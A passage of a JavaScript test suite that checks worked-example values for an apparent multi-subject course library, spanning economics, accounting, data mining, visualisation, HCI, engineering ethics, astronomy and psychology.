  const Ms = VCS.mstruct, mo = Ms.monopoly(), cn = Ms.cournot(), dl = Ms.dilemma();
  eq('monopoly 40 at 60, profit 1 600, DWL 800; shutdown 10; Cournot 80/3', [mo.Qm, mo.Pm, mo.profit, mo.DWL, +Ms.shutdownPrice().P.toFixed(6), +cn.q1.toFixed(6)], [40, 60, 1600, 800, 10, 26.666667]);
  eq('collusion dilemma payoffs', [dl.LL[0], +dl.HL[0].toFixed(2), +dl.HH[0].toFixed(2)], [800, 888.89, 711.11]);
  close('monopolistic competition long-run zero profit', Ms.monoComp(Ms.longRunA()).profit, 0, 1e-6);
  const Fs = VCS.fs, st = Fs.statements();
  eq('Harbour Traders: TB 78 000; GP 26 000; profit 12 720; SOFP 28 420 = 28 420', [st.dr, st.cr, st.gp, st.np, st.assets, st.liabEq], [78000, 78000, 26000, 12720, 28420, 28420]);
  eq('accounting equation holds after every transaction', Fs.equation().every(r => r.A === r.L + r.E), true);
  eq('disposal gain 550 000', Fs.disposal().gain, 550000);
  const Cf = VCS.cashflow, cf = Cf.cashFlow(), ra = Cf.ratios();
  eq('cash flow: CFO 9 500, CFI −7 200, CFF 500, cash 1 500 → 4 300; direct = indirect', [cf.cfo, cf.cfi, cf.cff, cf.closing, cf.receipts - cf.payments, cf.generated], [9500, -7200, 500, 4300, 12100, 12100]);
  eq('ratios: GP 40 %, current 3.02, quick 2, cover 19.6, gearing 24.2 %', [ra.gp, +ra.current.toFixed(2), ra.quick, ra.cover, +ra.gearing.toFixed(3)], [0.4, 3.02, 2, 19.6, 0.242]);
  eq('past-paper ratios: quick 1.18, GP 45.35 %, return on net worth 16.14 %', [+Cf.exam.quick.toFixed(2), +(100 * Cf.exam.gp).toFixed(2), +(100 * Cf.exam.ronw).toFixed(2)], [1.18, 45.35, 16.14]);
  const Cv = VCS.cvp, ov = Cv.overheads(), ab = Cv.abc(), cp = Cv.cvp(), mv = Cv.marginalVsAbsorption();
  eq('overheads: primary totals, final, OARs, job 8 000, over-absorbed 2 500', [ov.primary, ov.final, ov.oarM, ov.oarA, Cv.job().total, Cv.absorption().diff], [[141000, 92000, 44500, 22500], [181250, 118750], 25, 12.5, 8000, 2500]);
  eq('ABC per unit: traditional 24/30, ABC 13.6/82', [ab.perUnit.tradX, ab.perUnit.tradY, +ab.perUnit.abcX.toFixed(6), +ab.perUnit.abcY.toFixed(6)], [24, 30, 13.6, 82]);
  eq('CVP: BEP 4 000, MOS 2 000, target 7 000; absorption − marginal = 10 000', [cp.beU, cp.mos, cp.targetU, mv.diff, mv.check], [4000, 2000, 7000, 10000, 10000]);
}

// --- Data mining: FP-growth, outliers, cluster evaluation, grid clustering ---
{
  const F = VCS.fpg, fg = VCS.content['fp-growth'].G().verify, T = F.build(F.DB, 3);
  eq('FP-tree: f-list fcabmp, 11 nodes; p base {fcam:2, cb:1}', [T.h.items.join(''), fg.nodes, JSON.stringify(F.cpb(T, 'p'))], ['fcabmp', 11, JSON.stringify([{ path: ['f', 'c', 'a', 'm'], count: 2 }, { path: ['c', 'b'], count: 1 }])]);
  eq('FP-growth = brute-force subset counting (min_sup 3: 18 itemsets)', [fg.n, fg.keys], [18, fg.bkeys]);
  [2, 4].forEach(ms => { const a = F.mine(F.DB, ms).out.map(o => F.key(o.set) + o.sup).sort(), b = F.brute(F.DB, ms).map(o => F.key(o.set) + o.sup).sort(); eq(`FP-growth = brute force at min_sup ${ms}`, a, b); });
  const ov = VCS.content['outlier-detection'].G().verify;
  // reference values from scikit-learn LocalOutlierFactor(n_neighbors=5 / 3), computed on the points rounded to 3 decimals
  [3.5049, 5.618, 3.0949, 1.4272].forEach((w, i) => close(`LOF k=5 point ${[70, 71, 72, 0][i]} (scikit-learn)`, ov.lof[i], w, 5e-3));
  [4.3257, 9.4475, 2.6311].forEach((w, i) => close(`LOF k=3 point ${70 + i} (scikit-learn)`, ov.lof3[i], w, 5e-3));
  close('masking: z(24.0) = −2.83 (sample s)', ov.z, -2.8320, 1e-3);
  close('box-plot lower fence 28.5125', ov.lo, 28.5125, 1e-9);
  eq('IQR flags 24.0, 3σ flags nothing; local outlier rank 5 (k-dist) vs 3 (LOF)', [ov.iqrOut, ov.zOut, ov.rankLocal], [[24], [], [5, 3]]);
  const ce = VCS.content['cluster-evaluation'].G().verify;
  // silhouette and Rand index reference values from scikit-learn on the same labels
  [0.4748, 0.6663, 0.5664, 0.4693].forEach((w, i) => close(`mean silhouette k=${i + 2} (scikit-learn)`, ce.sil[i], w, 1e-4));
  close('Rand index k=3 (scikit-learn)', ce.ext3[3], 0.982, 1e-3); close('Rand index k=4 (scikit-learn)', ce.ext4[2], 0.930, 1e-3);
  eq('k=3 purity 74/75; WCSS decreasing; Hopkins clustered < uniform', [Math.round(ce.ext3[0] * 75), ce.wcss.every((v, i) => !i || v < ce.wcss[i - 1]), ce.H < 0.45 && ce.Hu > 0.5], [74, true, true]);
  const E = VCS.clEval, bc = E.external([0, 0, 0, 1, 1], [0, 0, 1, 1, 1]);
  close('BCubed precision on 5-object example = 11/15', bc.bp, 11 / 15, 1e-12); close('BCubed recall = 11/15', bc.br, 11 / 15, 1e-12);
  const gc = VCS.content['grid-clustering'].G().verify;
  gc.top.forEach((v, i) => close(`STING top cell from children = direct (${['n', 'mean', 'sd', 'min', 'max'][i]})`, v, gc.direct[i], 1e-9));
  const G = VCS.gridc, Sg = G.sting();
  for (let d = 1; d <= 8; d++) { const q = G.query(Sg, d), need = q.need, exhaustive = Sg.levels[3].flat().filter(c => c.n >= need).length; eq(`STING pruning loses no dense cell (δ = ${d})`, q.cells.length, exhaustive); }
  eq('CLIQUE τ=8: 35 candidates, 6 dense units, 2 clusters', [gc.cand, gc.dense, gc.clusters], [35, 6, 2]);
}

// --- Data cubes, NoSQL, information retrieval, proximity measures ---
{
  const dc = VCS.content['data-cube'].G().verify, Q = VCS.cube;
  eq('cube: 4-D has 16 cuboids, C(4,3) = 4 three-D; hierarchies 300', [Q.lattice(['a', 'b', 'c', 'd']).length, Q.binom(4, 3), Q.cuboidsWithHierarchies()], [16, 4, 300]);
  eq('every cuboid sums to the same total sales', dc.sums.every(v => v === dc.sums[0]), true);
  eq('cube cells per cuboid and iceberg (count ≥ 3) survivors', [dc.cells, dc.ice], [[1, 3, 3, 4, 7, 12, 9, 19], [1, 3, 2, 4, 5, 3, 5, 3]]);
  eq('multiway 40×400×4000, 4 chunks: ABC 156 000 (textbook), worst CBA 1 641 000, best order ABC', [dc.planes, dc.total, dc.worst, dc.best], [[100000, 40000, 16000], 156000, 1641000, 'ABC']);
  eq('query by brand, province, 2010: cuboids 1, 3, 4 answer, 3 cheapest', [dc.can, dc.pick], [[true, false, true, true], 3]);
  // brute-force iceberg check: a cell kept iff its count ≥ min_sup, counted directly from the facts
  Q.cube(Q.FACTS, Q.DIMS, 2).forEach(c => c.kept.forEach(cell => { const n = Q.FACTS.filter(f => c.dims.every((d, i) => f[d] === cell.key[i])).length; if (n < 2 || n !== cell.count) { fails++; console.error('✘ iceberg cell count', c.dims, cell.key); } else passes++; }));
  const ns = VCS.content['nosql-databases'].G().verify, N = VCS.nosql;
  eq('MongoDB queries: match counts and names', [ns.counts, ns.names[0], ns.names[4]], [[2, 2, 4, 4, 3], ['Amaya', 'Chathu'], ['Amaya', 'Bimal', 'Chathu']]);
  eq('projection drops _id and keeps name, gpa', JSON.stringify(ns.proj[0]), JSON.stringify({ name: 'Amaya', gpa: 3.6 }));
  eq('Cypher: deploy reachable by Alice (Admins), Carol and Dan (Ops)', ns.graph, ['alice>admins', 'carol>ops', 'dan>ops']);
  eq('consistent hashing 4 → 5 nodes moves far fewer keys than mod n', [ns.rb.ring < ns.rb.mod / 2, ns.rb.ring, ns.rb.mod], [true, 8, 27]);
  // every key that changes owner on the ring must move to the new node
  { const A = N.ring(4), B = N.ring(5); eq('moved keys all go to the joining node', N.KEYS.filter(k => N.owner(A, k)[0] !== N.owner(B, k)[0]).every(k => N.owner(B, k)[0] === 'node-E'), true); }
  eq('quorum N=3: R=W=2 strong, R=W=1 not', [ns.q1.strong, ns.q2.strong], [true, false]);
  const ir = VCS.content['information-retrieval'].G().verify, I = VCS.ir;
  eq('IR: 29 terms; data AND mining = D1 D2 D6 in 5 comparisons; ranking 6, 1, 2', [ir.vocab, ir.and, ir.steps, ir.order.slice(0, 3)], [29, [0, 1, 5], 5, [5, 0, 1]]);
  ['data', 'mining', 'point', 'document', 'find'].forEach((a, k) => { const b = ['mining', 'document', 'data', 'find', 'point'][k], set = (I.IDX.get(I.stem(b)) || []).map(p => p.d), got = I.intersect(a, b).out, want = (I.IDX.get(I.stem(a)) || []).map(p => p.d).filter(d => set.includes(d)); eq(`postings merge = set intersection (${a} AND ${b})`, got, want); });
  close('idf(text) = log10 6', ir.idfText, Math.log10(6), 1e-12);
  close('AP of perfect ranking = 1', ir.AP, 1, 1e-12); close('AP of D1, D4, D2, D6 … = (1 + 2/3 + 3/4)/3', ir.altAP, (1 + 2 / 3 + 3 / 4) / 3, 1e-12);
  // cosine scores computed independently from raw counts
  { const M = I.tfidf(), q = M.vec(I.QUERY); const d6 = M.D[5], dot = [...q.entries()].reduce((s, [t, w]) => s + w * (d6.get(t) || 0), 0); close('cosine(query, D6) recomputed', ir.scores[0], dot, 1e-12); }
  const px = VCS.content['proximity-measures'].G().verify, r2 = v => +v.toFixed(2);
  eq('asymmetric binary: Jack–Mary 0.33, Jack–Jim 0.67, Jim–Mary 0.75 (textbook)', px.asym.map(r2), [0.33, 0.67, 0.75]);
  eq('Minkowski matrices (textbook): Manhattan, Euclidean, supremum', [px.M1.flat(), px.M2.flat().map(r2), px.Mi.flat()], [[5, 3, 6, 6, 1, 7], [3.61, 2.24, 5.1, 4.24, 1, 5.39], [3, 2, 5, 3, 1, 5]]);
  eq('mixed-type matrix (textbook): 0.85 0.65 0.83 0.13 0.71 0.79', px.mixed.flat().map(r2), [0.85, 0.65, 0.83, 0.13, 0.71, 0.79]);
  close('cosine(D1, D2) = 0.94 (textbook)', px.cos, 25 / (Math.sqrt(42) * Math.sqrt(17)), 1e-12);
  eq('Minkowski h=1,2,∞ are metrics; h=0.5 is not', [1, 2, Infinity].map(h => VCS.prox.isMetric(VCS.prox.PTS, (a, b) => VCS.prox.minkowski(a, b, h))).concat(VCS.prox.isMetric(VCS.prox.PTS, (a, b) => VCS.prox.minkowski(a, b, 0.5))), [true, true, true, false]);
}


// Visualisation design — framework, perception, Tufte/van Wijk, tabular, network/spatial, interaction
{
  const fw = VCS.content['vis-analysis-framework'].G().verify;
  eq('attribute types of the district table', fw.types, ['categorical/none', 'categorical/none', 'ordinal/sequential', 'quantitative/sequential', 'quantitative/diverging', 'ordinal/cyclic', 'quantitative/sequential', 'quantitative/sequential']);
  eq('trade balance = exports − imports', fw.bal, VCS.visfw.ROWS.map(r => r[6] - r[7]));
  eq('search: lookup, locate, browse, explore', fw.search, ['lookup', 'locate', 'browse', 'explore']);
  const pc = VCS.content['visual-perception'].G().verify;
  close('Stevens: area ×2 looks ×2^0.7', pc.ar, Math.exp(0.7 * Math.LN2), 1e-12); close('radius ×2 → area ×4 looks ×2.64', pc.ar4, Math.exp(0.7 * Math.log(4)), 1e-12);
  eq('Weber k = 0.03: 1→1.05 noticed, 20→20.05 not', [pc.w1, pc.w2], [true, false]);
  close('WCAG contrast #777 on white = 4.48 (published)', pc.c1, 4.48, 5e-3); close('black on white = 21', pc.c2, 21, 1e-9);
  eq('conjunction search model 575 / 950 ms', [pc.rt10, pc.rt40], [575, 950]);
  const dp = VCS.content['vis-design-principles'].G().verify;
  close('Tufte fuel-economy lie factor 14.8 (published)', dp.fuel, 14.8, 0.05); close('truncated axis 50→55 from 45: lie factor 10', dp.trunc, 10, 1e-9); close('2D icon ×1.5: lie factor 2.5', dp.icon, 2.5, 1e-9);
  close('data-ink 48/142', dp.r0, 48 / 142, 1e-12); close('data-ink after editing 48/64', dp.r4, 0.75, 1e-12);
  eq('van Wijk F (hand: 2000·150 − 100000 − 25000) and break-even', [dp.F, dp.be, dp.F3], [175000, 19, 3 * 40 * 150 - 100000 - 1500]);
  const tb = VCS.content['tabular-idioms'].G().verify, T = VCS.tabular;
  eq('bars by value: East, North, Central, West, South', tb.ord.map(i => T.REGIONS[i]), ['East', 'North', 'Central', 'West', 'South']);
  eq('indexed Q4 values', tb.ix, T.SALES.map(r => +(r[3] / r[0] * 100).toFixed(1)));
  // crossings = discordant pairs, recomputed by counting inversions after sorting by the first axis
  { const inv = (a, b) => { const o = T.CARS.map((c, i) => i).sort((p, q) => T.CARS[p][a] - T.CARS[q][a]); let c = 0; for (let i = 0; i < o.length; i++) for (let j = i + 1; j < o.length; j++) if (T.CARS[o[i]][a] < T.CARS[o[j]][a] && T.CARS[o[i]][b] > T.CARS[o[j]][b]) c++; return c; }; eq('parallel-coordinate crossings = inversions', tb.cr, [inv(0, 3), inv(2, 3), inv(0, 4)]); }
  close('mpg–weight Pearson r', tb.r, -0.9261180261448583, 1e-12);
  const nv = VCS.content['network-spatial-vis'].G().verify, NV = VCS.netvis;
  eq('force-directed: 12 crossings at random start → 0', [nv.c0, nv.c1], [12, 0]);
  { const o = NV.bfsOrder(), ok = o.every((v, i) => i === 0 || NV.neighbours(v).some(u => o.indexOf(u) < i)); eq('BFS order is a valid traversal covering all nodes', [ok, new Set(o).size], [true, 10]); }
  eq('matrix spread scrambled 57 → BFS 27', [nv.spreadS, nv.spreadB], [57, 27]);
  { const tot = NV.FILES.reduce((a, b) => a + b[1], 0); eq('squarified areas ∝ sizes', nv.areas.map(a => +a.toFixed(6)), NV.FILES.map(f => +(f[1] / tot * 0.6).toFixed(6))); }
  eq('worst aspect: slice-and-dice 60, squarified < 3', [Math.round(nv.sd), nv.sq < 3], [60, true]);
  eq('rates per 1 000 people', nv.rates.map(v => +v.toFixed(2)), [0.4, 0.32, 0.45, 0.3, 0.5, 0.25, 0.5, 0.2, 0.5]);
  eq('quantile classes hold 3 provinces each', [0, 1, 2].map(k => nv.qu.filter(c => c === k).length), [3, 3, 3]);
  eq('equal-interval classes (width 0.1 from 0.2)', nv.eq, nv.rates.map(v => Math.min(2, Math.floor(Math.round((v - 0.2) * 1000) / 100))));
  const iv = VCS.content['interactive-views'].G().verify, IV = VCS.interact;
  eq('brush size 180–240 counted directly', iv.sel, IV.HOUSES.filter(h => h.size >= 180 && h.size <= 240).length);
  eq('linked histogram: totals 48 and selected sum', [iv.all.reduce((a, b) => a + b, 0), iv.s.reduce((a, b) => a + b, 0)], [48, iv.sel]);
  eq('filter age < 20 counted directly', iv.flt, IV.HOUSES.filter(h => h.age < 20).length);
  [4 / 7, 0.8, 1].forEach((w, k) => close(`fisheye d = 3: g(${[0.25, 0.5, 1][k]})`, iv.g[k], w, 1e-12));
  { const h = 1e-6, num = (IV.fisheye(h, 3) - IV.fisheye(0, 3)) / h, num1 = (IV.fisheye(1, 3) - IV.fisheye(1 - h, 3)) / h; close('fisheye magnification at focus = numerical derivative', num, iv.m[0], 1e-4); close('fisheye magnification at edge = numerical derivative', num1, iv.m[1], 1e-4); }
}
{
  const hc = VCS.content['human-cognition'].G().verify, H = VCS.human;
  eq('MHP simple reaction: 100 + 70 + 70 = 240 (range 105–470)', [hc.rt, hc.rtLo, hc.rtHi], [240, 50 + 25 + 30, 200 + 170 + 100]);
  eq('Hick–Hyman: 200 + 150·log2(n+1) for 15 → 800, 7 → 650', [hc.hf, hc.h7, H.hick(1)], [800, 650, 350]);
  close('power law of practice T10 = 20·10^−0.4', hc.p10, 20 * Math.pow(10, -0.4), 1e-9); eq('trials to reach 6 s = ceil((20/6)^2.5)', hc.t6, Math.ceil(Math.pow(20 / 6, 2.5)));
  close('retention e^(−t/S) at t = S', H.retention(5, 5), Math.exp(-1), 1e-12);
  const fk = VCS.content['fitts-law-klm'].G().verify, F = VCS.fitts;
  eq('Fitts: ID log2(D/W + 1) with D 300, W 20 → 4; MT 50 + 150·4 = 650', [fk.id, fk.mt], [4, 650]);
  close('Fitts MT for D 300, W 40 (3.09 bits)', fk.mt2, 50 + 150 * Math.log2(300 / 40 + 1), 1e-9); eq('MT(448, 64) = 50 + 150·3 = 500', fk.mt448, 500);
  close('throughput = ID / MT (bits/s)', fk.tp, 4 / 0.65, 1e-9);
  { const P = F.TRIALS.map(t => [F.ID(t[0], t[1]), t[2]]), n = P.length, mx = P.reduce((s, p) => s + p[0], 0) / n, my = P.reduce((s, p) => s + p[1], 0) / n, b = P.reduce((s, p) => s + (p[0] - mx) * (p[1] - my), 0) / P.reduce((s, p) => s + (p[0] - mx) ** 2, 0);
    close('least-squares slope b (numpy polyfit 131.988)', fk.b, b, 1e-9); close('intercept a (numpy 101.717)', fk.a, my - b * mx, 1e-9); close('slope b matches numpy', fk.b, 131.988, 1e-3); }
  eq('KLM method times (operator sums)', fk.t.map(v => +v.toFixed(2)), F.METHODS.map(m => +F.parse(m[1]).reduce((s, o) => s + F.OPS[o], 0).toFixed(2)));
  const im = VCS.content['interaction-models'].G().verify;
  eq('Norman tickets: 3 execution, 3 evaluation', [im.g.execution, im.g.evaluation], [3, 3]);
  eq('frequency layout', im.freq, ['Temp +', 'Temp −', 'Save', 'Mode', 'Schedule', 'Power']);
  const hu = VCS.content['usability-heuristics'].G().verify, HU = VCS.heur;
  eq('severity means = row averages', hu.means, HU.FINDINGS.map(f => f[2].reduce((a, b) => a + b, 0) / 4).sort((a, b) => b - a));
  close('Nielsen–Landauer 5 evaluators: 1 − 0.69^5', hu.f5, 1 - Math.pow(0.69, 5), 1e-12);
  { let i = 1; while (1 - Math.pow(0.69, i) < 0.9) i++; eq('evaluators for 90% (λ 0.31)', hu.n90, i); }
  const ue = VCS.content['usability-evaluation'].G().verify, UE = VCS.ueval;
  close('Welch t (scipy 3.409135)', ue.wt, 3.409135, 1e-5); close('Welch df (scipy 13.163)', ue.wdf, 13.163023, 1e-5); close('Welch p (scipy 0.0045847)', ue.wp, 0.0045847, 1e-6);
  close('paired t (scipy 12.252600)', ue.pt, 12.2526003, 1e-6); close('paired p (scipy 5.528e-6)', ue.pp, 5.528068e-6, 1e-10);
  { const s = r => r.reduce((a, v, i) => a + (i % 2 === 0 ? v - 1 : 5 - v), 0) * 2.5; eq('SUS = 2.5 × (odd − 1, 5 − even) sums', ue.sus, UE.RESPONSES.map(s)); }
  eq('balanced Latin square: every position, each ordered pair once', [ue.lc.everyPos, ue.lc.maxPair, ue.lc.pairs], [true, 1, 12]);
  const ud = VCS.content['universal-design'].G().verify, UD = VCS.udesign;
  close('WCAG contrast white on #0066cc = 5.57 (published)', ud.blue, 5.57, 5e-3); close('#595959 on white = 7.00 (published)', ud.c2, 7.0, 1e-2); close('black on white = 21', UD.contrast('#000', '#fff'), 21, 1e-12);
  eq('#9e9e9e fails AA; 30 px target AA not AAA', [ud.c1AA, ud.t.AA, ud.t.AAA], [false, true, false]);
  eq('audit POUR counts sum to 8', ud.pour.reduce((s, p) => s + p[1], 0), UD.AUDIT.length);
}
{
  const ef = VCS.content['ethics-foundations'].G().verify, EF = VCS.ethfound;
  eq('legal–ethical quadrant: 2 acts in each cell', ef.counts.map(c => c[1]), [2, 2, 2, 2]);
  eq('quadrant counts equal direct filtering', ef.counts.map(c => c[1]), EF.QUADS.map(q => EF.ACTS.filter(a => EF.quadrant(a[1], a[2]) === q).length));
  eq('6 intrinsic values; 2 ethics–morals clashes', [ef.intrinsic, ef.clash], [6, 2]);
  close('situational model is 0.5 at P0', ef.half, 0.5, 1e-12);
  const et = VCS.content['ethical-theories'].G().verify;
  eq('utilitarian totals by hand: A 5−500+980, B 3−8−100+980, C −4−500', et.u, [5 - 500 + 4900 * 0.2, 3 - 8 - 100 + 4900 * 0.2, -4 - 5000 * 0.1]);
  eq('utilitarian picks B, egoist picks A', [et.util, et.egoist], [1, 0]);
  eq('crossover: smallest n with 995 − 1.2n < −504', et.x, Math.floor(1499 / 1.2) + 1);
  eq('rights abridged A 2, B 0, C 1', et.rv, [2, 0, 1]);
  const ed = VCS.content['ethical-decision-making'].G().verify, KG = VCS.kallman;
  eq('five facts raise ethical issues', ed.issues, 5);
  eq('harm 11 vs 1, benefit 3 vs 7, net −8 vs 6', [ed.H.do, ed.H.not, ed.B.do, ed.B.not, ed.net.do, ed.net.not], [11, 1, 3, 7, -8, 6]);
  eq('all seven lenses keep confidential at urgency 0; imminent danger → disclose', [ed.nNot, ed.nDo, ed.choice, ed.choice3], [7, 0, 'keep confidential', 'disclose']);
  { let u = 0; while (!(2 * u - 8 > 6 - 3 * u)) u++; eq('net-benefit flip at 2u − 8 > 6 − 3u', ed.flip, u); }
  { const c3 = KG.conseq(3); eq('urgency 3 net: do −2, not −3', [c3.net.do, c3.net.not], [-2, -3]); }
  const ce = VCS.content['codes-of-ethics'].G().verify;
  eq('IESL 9+5+6+10+2+9+2+2 = 45; SE Code 80; IFIP 25', [ce.iesl, ce.se, ce.ifip], [45, 80, 25]);
  eq('6 of 8 scenarios are offences; 2 IESL principles without an NSPE canon', [ce.offences, ce.unmapped], [6, 2]);
  eq('the objective security statement engages no ECSL clause and is not an offence', [VCS.ecodes.byCode(['truthful']).find(x => x[0] === 'ECSL')[1].length, VCS.ecodes.SCENARIOS[3][2]], [0, false]);
  const ep = VCS.content['engineering-profession'].G().verify;
  eq('ECSL council 3 + 1 + 7 + 4 + 1 + 1 = 17', [ep.council, ep.ex, ep.nom], [17, 4, 13]);
  eq('chartered vs not at 12 years; CEO at 25', [...ep.c12, ep.c25], ['Deputy General Manager', 'Senior Engineer', 'Chief Executive Officer']);
  eq('missing B paper blocks chartership', ep.regs[2][1], 'Associate member (AMIE)');
  eq('3-year degree → Sydney Accord, Affiliate member, Affiliate Engineer', ep.regs[3], ['Sydney Accord', 'Affiliate member', 'Affiliate Engineer']);
  const wj = VCS.content['workplace-justice'].G().verify, WJ = VCS.workjust;
  eq('same-day biased inquiry: 6 violations; no reasons: 1; fair: 0', wj.iq, [6, 1, 0]);
  eq('quiz: only refusal (1) is insubordination', wj.rf, ['Insubordination', 'Justified', 'Justified', 'Justified']);
  eq('quiz: valid informed consent in cases (2) and (5)', wj.valid, [2, 5]);
  eq('De George: 1–3 permissible, 1–5 obligatory, 1 only not justified', wj.wb, ['permissible', 'obligatory', 'not yet justified']);
  eq('14 days’ notice satisfies the preparation-time rule', WJ.inquiry({ notice: true, prepDays: 14, advice: true, evidence: true, cross: true, reasons: true }), []);
}
// Astronomy & cosmology — units, Kepler, parallax, magnitudes, blackbody, fusion budget, galactic dynamics, Hubble's law, Drake
{
  const AS = VCS.astro, Kc = AS.K;
  close('1 pc = 3.2616 ly', Kc.PC_LY, 3.2616, 1e-4);
  close('1 pc = 206 265 AU', Kc.PC_AU, 206264.8, 0.5);
  const ss = VCS.content['solar-system'].G().verify;
  close('scale model: Sun 1.39 m', ss.model.sun, 1.3927, 1e-6);
  close('scale model: Earth 150 m from the Sun', ss.model.earthDist, 149.6, 0.01);
  close('scale model: Proxima ≈ 40 000 km', ss.model.proxima / 1000, 4.2465 * 9.4607e12 / 1e9, 50);
  close('Kepler: Jupiter at 5.203 AU → 11.87 y', ss.P[4], Math.pow(5.203, 1.5), 1e-9);
  close('Kepler: Neptune ≈ 164.9 y', ss.P[7], 164.89, 0.01);
  close('light from the Sun takes 8.32 minutes', ss.lightEarth, 149597870.7 / 299792.458 / 60, 1e-9);
  eq('four planets inside the frost line', ss.inside, 4);
  const ms = VCS.content['measuring-stars'].G().verify;
  close('Proxima 0.772″ → 1.295 pc', ms.pc, 1 / 0.772, 1e-12);
  close('Proxima → 4.22 ly', ms.ly, 3.26156 / 0.772, 1e-3);
  close('0.5″ → 6.52 ly', ms.ly05, 6.523, 1e-3);
  close('one magnitude = 2.512', ms.step, Math.pow(100, 0.2), 1e-12);
  close('Sun vs full Moon ≈ 398 107×', ms.moons, Math.pow(100, 14 / 5), 1e-6);
  close('Sun absolute magnitude 4.83', ms.sunM, 4.83, 0.01);
  close('m = 10, M = 0 → 1 000 pc', ms.d1000, 1000, 1e-9);
  close('Betelgeuse √60000 × (5800/3500)² ≈ 672.7 R☉', ms.betel, Math.sqrt(60000) * (5800 / 3500) ** 2, 1e-9);
  eq('H-R classes of the nine sample stars', ms.classes, ['main sequence', 'main sequence', 'main sequence', 'main sequence', 'giant', 'giant', 'supergiant', 'supergiant', 'white dwarf']);
  eq('spectral types', ms.types, ['G', 'A', 'A', 'M', 'K', 'K', 'B', 'M', 'B']);
  const sn = VCS.content['the-sun'].G().verify;
  close('mass defect 0.71%', sn.frac, (4 * 1.007825 - 4.002603) / (4 * 1.007825), 1e-12);
  close('26.7 MeV per helium', sn.MeV, 26.73, 0.01);
  close('L/c² = 4.26 × 10⁹ kg/s', sn.massLoss, 3.828e26 / 299792458 ** 2, 1);
  close('≈ 598 million tonnes of hydrogen per second', sn.hydrogen / 1e9, 598.3, 0.1);
  close('neutrino flux ≈ 6.4 × 10¹⁰ /cm²/s', sn.flux / 1e10, 6.36, 0.01);
  close('lifetime ≈ 10.5 Gyr', sn.life / 1e9, 10.53, 0.01);
  close('rotation at 60° = 25 + 10 × 0.75 = 32.5 d', sn.rot60, 32.5, 1e-9);
  close('equator gains 360 × 30 × (1/25 − 1/35) on the pole', sn.lag30, 360 * 30 * (1 / 25 - 1 / 35), 1e-9);
  const mw = VCS.content['milky-way'].G().verify;
  close('solar orbit ≈ 223 Myr', mw.P, 2 * Math.PI * 8000 * 3.0857e13 / 220 / 3.15576e7 / 1e6, 0.01);
  close('mass inside 8 kpc ≈ 9.0 × 10¹⁰ M☉', mw.m8 / 1e10, 9.0, 0.01);
  close('flat curve to 40 kpc: 5× the mass, 80% dark', mw.dark40, 0.8, 1e-12);
  eq('Sgr A*: 1000³ / 16² = 3 906 250 M☉', mw.bh, 3906250);
  close('21-cm at 21.113 cm → ≈ 99 km/s', mw.v21, 299792.458 * 0.007 / 21.106, 1e-6);
  const gl = VCS.content['galaxies-distance-ladder'].G().verify;
  close('Cepheid P = 30 d → M = −5.21', gl.Mc, -2.43 * (Math.log10(30) - 1) - 4.05, 1e-12);
  close('m = 25 → d ≈ 11.0 Mpc', gl.d / 1e6, Math.pow(10, (25 - gl.Mc + 5) / 5) / 1e6, 1e-9);
  close('z = 0.20 → 59 958 km/s (not 75 000)', gl.zv, 0.2 * 299792.458, 1e-9);
  close('relativistic z = 0.2 → 54 061 km/s', gl.vRel, 299792.458 * (1.44 - 1) / (1.44 + 1), 1e-6);
  close('d = v/71 ≈ 844 Mpc', gl.zd, 59958.4916 / 71, 1e-6);
  close('Hubble time 1/71 ≈ 13.77 Gyr', gl.tH, 977.8 / 71, 0.01);
  eq('Type Ia m = 20.7, M = −19.3 → 1 000 Mpc', Math.round(gl.sn / 1e6), 1000);
  eq('axes 10 × 4 → E6', gl.e, 'E6');
  eq('300 Mpc reachable by Type Ia and Hubble’s law only', gl.m300, ['Type Ia supernovae', 'Hubble’s law']);
  const cl = VCS.content['cosmology-life'].G().verify;
  close('CMB peak 1.063 mm', cl.peak * 1000, 2.897771955 / 2.725, 1e-9);
  close('CMB at z = 1 100 ≈ 3 000 K', cl.T1100, 2.725 * 1101, 1e-9);
  close('γ(0.8c) = 5/3', cl.gamma, 5 / 3, 1e-12);
  close('10 home years = 6 ship years', cl.moving, 6, 1e-12);
  close('useful DNA ≈ 3.3%', cl.pct, 100 / 30, 1e-9);
  close('Drake optimistic = 10', cl.op, 10, 1e-9);
  close('Drake pessimistic = 0.05', cl.pe, 0.05, 1e-12);
  close('10 m/s² ≈ 1.02 g', cl.g10, 10 / 9.81, 1e-12);
}
// Psychology — correlational fit, Rescorla–Wagner, Big Five scoring, Erikson, Falconer, EI profile, Holmes–Rahe, Yerkes–Dodson, decision matrices, Johari, SMART
{
  const PF = VCS.psyfound, PA = VCS.psyappr, PE = VCS.personality, EI = VCS.emotint, SM = VCS.stressmgmt, AD = VCS.attdec, RS = VCS.relself;
  eq('four goals classify the six questions', PF.QUESTIONS.map(q => PF.classify(q[0] !== undefined && typeof q !== 'string' ? q[0] : q)), [0, 1, 2, 3, 0, 1]);
  const ft = PF.fit(PF.STUDY);
  close('study fit intercept 40.18', ft.a, 40.18, 0.01); close('study fit slope 3.607', ft.b, 3.607, 0.001); close('study r = 0.990', ft.r, 0.9899, 1e-4);
  eq('Freud stage at 4 → Phallic, at 8 → Latency', [4, 8].map(t => { const st = PA.stageAt(t); return String(st.name || st.stage || (Array.isArray(st) ? st[0] : st)).split(' ')[0]; }), ['Phallic', 'Latency']);
  eq('approach classifier', PA.approachOf ? PA.EXPLAIN.map(e => PA.approachOf(typeof e === 'string' ? e : e[0])) : 0, ['Biological', 'Behavioural', 'Cognitive', 'Psychodynamic', 'Humanistic']);
  eq('Maslow: lowest unmet need', PA.motivating([true, true, false, false, false]), 'Love and belonging');
  eq('Big Five of the sample', PE.bigFive(PE.SAMPLE), [6.5, 5.5, 5.5, 6, 3]);
  eq('all-neutral answers → 4s', PE.bigFive(PE.ITEMS.map(() => 4)), [4, 4, 4, 4, 4]);
  eq('Erikson stage at 23 and 50', [PE.eriksonAt(23), PE.eriksonAt(50)], [5, 6]);
  const fa = PE.falconer(0.5, 0.25); close('Falconer h² = 2(0.5 − 0.25)', fa.h2, 0.5, 1e-12); close('Falconer c² = 0', fa.c2, 0, 1e-12);
  const pr = EI.profile(EI.SAMPLE); eq('EI quadrant totals', pr.tot, [13, 7, 11, 10]); eq('EI weakest quadrant = self-management', pr.weakest, 1);
  eq('EI behaviours → quadrants', EI.BEHAVIOURS.map(b => EI.quadrantOf(typeof b === 'string' ? b : b[0])), [0, 1, 2, 3]);
